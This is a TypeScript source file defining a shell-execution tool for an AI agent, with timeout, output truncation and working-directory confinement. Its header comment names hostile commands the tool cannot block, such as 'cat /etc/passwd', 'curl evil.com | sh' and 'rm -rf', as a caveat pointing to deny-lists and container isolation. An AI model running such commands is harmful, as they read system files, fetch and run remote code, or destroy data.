// Run a shell command. Captures stdout + stderr + exit code,
// truncates output, enforces a timeout.
//
// The command's cwd defaults to the agent's working directory.
// If the agent passes its own cwd, we still confine it to inside
// the working directory via safeResolve.
//
// Caveat: bash itself can still touch anything outside the wd
// (cat /etc/passwd, curl evil.com | sh, rm -rf, ...). safeResolve
// only constrains where bash *starts*. Real bash sandboxing
// belongs in the pre-tool hook (deny-list of dangerous patterns)
// and/or container-level isolation, not in this tool.

import { tool } from 'ai'
import { z } from 'zod'
import { safeResolve } from './_path.ts'
import type { ToolContext } from './index.ts'

const MAX_OUTPUT_CHARS = 10_000
const DEFAULT_TIMEOUT_MS = 120_000

export const inputSchema = z.object({
  command: z.string().describe('Shell command line to execute'),
  cwd: z.string().optional().describe(
    'Working directory for the command (relative to the agent ' +
    'working directory). Defaults to the agent working directory.',
  ),
  timeout_ms: z.number().optional().describe(
    `Kill the command if it runs longer than this. Default ${DEFAULT_TIMEOUT_MS}ms.`,
  ),
})

export const bash = tool({
  description:
    'Run a shell command and return its exit code, stdout, and ' +
    `stderr. Output capped at ${MAX_OUTPUT_CHARS} chars per stream; ` +
    `default timeout ${DEFAULT_TIMEOUT_MS / 1000}s.`,
  inputSchema,
})

function shellExec(): string[] {
  if (process.platform !== 'win32') return ['bash', '-c']
  return ['bash', '-c']  // Windows users need git-bash on PATH; cmd fallback inside handler
}

export async function bashHandler(
  input: z.infer<typeof inputSchema>,
  ctx: ToolContext,
): Promise<string> {
  const timeoutMs = input.timeout_ms ?? DEFAULT_TIMEOUT_MS
  const cwd = input.cwd
    ? safeResolve(ctx.workingDir, input.cwd)
    : ctx.workingDir
  const [shell, ...shellArgs] = shellExec()

  let proc
  try {
    proc = Bun.spawn([shell!, ...shellArgs, input.command], {
      cwd,
      stdout: 'pipe',
      stderr: 'pipe',
    })
  } catch (err) {
    if (process.platform === 'win32') {
      proc = Bun.spawn(['cmd', '/c', input.command], {
        cwd,
        stdout: 'pipe',
        stderr: 'pipe',
      })
    } else {
      throw err
    }
  }

  let timedOut = false
  const timeoutHandle = setTimeout(() => {
    timedOut = true
    proc.kill()
  }, timeoutMs)

  await proc.exited
  clearTimeout(timeoutHandle)

  const stdout = truncate(await new Response(proc.stdout).text())
  const stderr = truncate(await new Response(proc.stderr).text())

  const status = timedOut
    ? `TIMED OUT after ${timeoutMs}ms`
    : `exit ${proc.exitCode ?? '?'}`

  return [
    status,
    stdout.length > 0 ? `--- stdout ---\n${stdout}` : '',
    stderr.length > 0 ? `--- stderr ---\n${stderr}` : '',
  ]
    .filter((s) => s.length > 0)
    .join('\n')
}

function truncate(s: string): string {
  if (s.length <= MAX_OUTPUT_CHARS) return s
  return s.slice(0, MAX_OUTPUT_CHARS) + `\n... (truncated, ${s.length - MAX_OUTPUT_CHARS} more chars)`
}
